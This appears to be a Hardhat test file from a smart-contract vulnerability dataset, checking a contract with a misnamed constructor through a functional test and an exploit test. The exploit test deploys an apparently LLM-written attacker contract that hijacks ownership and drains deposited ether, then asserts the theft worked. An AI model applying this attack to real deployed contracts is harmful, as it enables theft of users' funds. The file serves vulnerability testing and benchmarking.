const fs = require("fs");
const path = require("path");
const { expect } = require("chai");
const { ethers, network } = require("hardhat");

describe("incorrect_constructor_name1 access control", function () {
  const json = JSON.parse(
    fs.readFileSync(
      path.join(
        __dirname,
        "../../artifacts/contracts/dataset/access_control/incorrect_constructor_name1.sol/Missing.json"
      )
    )
  );

  async function deployVictim() {
    const F = await ethers.getContractFactory(json.abi, json.bytecode);
    const victim = await F.deploy();
    await victim.waitForDeployment();
    return victim;
  }

  it("functional check", async function () {
    const [owner, user] = await ethers.getSigners();
    const victim = await deployVictim();
    const addr = await victim.getAddress();

    // Honest user deposits ether into the contract via the payable fallback.
    const amount = ethers.parseEther("1");
    await (await user.sendTransaction({ to: addr, value: amount })).wait();
    expect(await ethers.provider.getBalance(addr)).to.equal(amount);

    // On the vulnerable original the constructor was never run, so ownership
    // must be claimed via the mis-named function. On a correct fix the
    // constructor already set the deployer as owner (no such function exists).
    const hasIamMissing = json.abi.some((e) => e.name === "IamMissing");
    if (hasIamMissing) {
      await (await victim.connect(owner).IamMissing()).wait();
    }

    // The owner withdraws the funds held by the contract.
    const before = await ethers.provider.getBalance(owner.address);
    const tx = await victim.connect(owner).withdraw();
    const rcpt = await tx.wait();
    const gas = rcpt.gasUsed * rcpt.gasPrice;
    const after = await ethers.provider.getBalance(owner.address);

    expect(await ethers.provider.getBalance(addr)).to.equal(0n);
    expect(after).to.equal(before + amount - gas);
  });

  it("exploit", async function () {
    const [owner, user] = await ethers.getSigners();
    const victim = await deployVictim();
    const victimAddr = await victim.getAddress();

    // Victim holds other users' funds.
    const amount = ethers.parseEther("3");
    await (await user.sendTransaction({ to: victimAddr, value: amount })).wait();
    expect(await ethers.provider.getBalance(victimAddr)).to.equal(amount);

    const AF = await ethers.getContractFactory(
      "contracts/llm/incorrect_constructor_name1_attack.sol:IncorrectConstructorAttack"
    );
    const attacker = await AF.deploy(victimAddr);
    await attacker.waitForDeployment();
    const attackerAddr = await attacker.getAddress();

    expect(await ethers.provider.getBalance(attackerAddr)).to.equal(0n);

    // Attacker hijacks ownership and drains the victim.
    await (await attacker.connect(owner).pwn()).wait();

    // Attack succeeded: all victim funds are now in the attacker contract.
    expect(await ethers.provider.getBalance(victimAddr)).to.equal(0n);
    expect(await ethers.provider.getBalance(attackerAddr)).to.equal(amount);
  });
});
